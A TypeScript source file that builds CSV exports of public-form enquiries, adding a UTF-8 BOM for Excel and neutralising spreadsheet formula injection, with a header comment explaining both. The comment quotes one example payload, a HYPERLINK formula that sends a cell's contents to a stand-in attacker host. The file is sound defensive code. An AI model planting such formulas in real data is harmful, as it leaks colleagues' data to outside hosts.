/**
 * CSV generation for the enquiry export.
 *
 * Two things here are easy to get wrong and both produce silent corruption
 * rather than an error, so they are handled explicitly and unit-tested.
 *
 * ── 1. Excel and UTF-8 ──────────────────────────────────────────────────────
 *
 * Excel does not detect UTF-8 in a `.csv` on its own; it decodes as the system
 * codepage. Opening a Vietnamese export without a byte-order mark turns
 * `Nguyễn Thị Hà` into `NguyÃªÌ„n ThiÌ£ HaÌ€`, and the person who opened it
 * reasonably concludes the software is broken. The BOM costs three bytes and
 * fixes it everywhere that matters.
 *
 * ── 2. Formula injection ────────────────────────────────────────────────────
 *
 * Every field in this export is text a stranger typed into a public form. A
 * cell beginning `=`, `+`, `-`, `@`, or a tab/CR is treated by Excel and Google
 * Sheets as a formula, so a submitted name of
 * `=HYPERLINK("https://evil.example/"&A1,"Click")` becomes a live link built
 * from a colleague's data the moment someone opens the file. Prefixing those
 * cells with an apostrophe forces them to text — the display value is unchanged
 * in a spreadsheet, and the raw file stays readable.
 *
 * This is the standard mitigation (OWASP calls it CSV injection). It belongs
 * here rather than at the input boundary, because the value is only dangerous
 * in a spreadsheet — rejecting it on the way in would refuse legitimate names.
 */

const RISKY_PREFIX = /^[=+\-@\t\r]/

export function escapeCsvCell(value: string): string {
  const neutralised = RISKY_PREFIX.test(value) ? `'${value}` : value

  // RFC 4180: quote when the value contains a delimiter, a quote or a newline;
  // escape embedded quotes by doubling them.
  if (/[",\r\n]/.test(neutralised)) {
    return `"${neutralised.replace(/"/g, '""')}"`
  }
  return neutralised
}

export function toCsvRow(cells: readonly (string | null | undefined)[]): string {
  return cells.map((cell) => escapeCsvCell(cell ?? '')).join(',')
}

/** The UTF-8 BOM. See note 1 above. */
export const CSV_BOM = '\uFEFF'

export function toCsv(rows: readonly (readonly (string | null | undefined)[])[]): string {
  // CRLF, per RFC 4180 — the line ending Excel expects on every platform.
  return CSV_BOM + rows.map(toCsvRow).join('\r\n') + '\r\n'
}
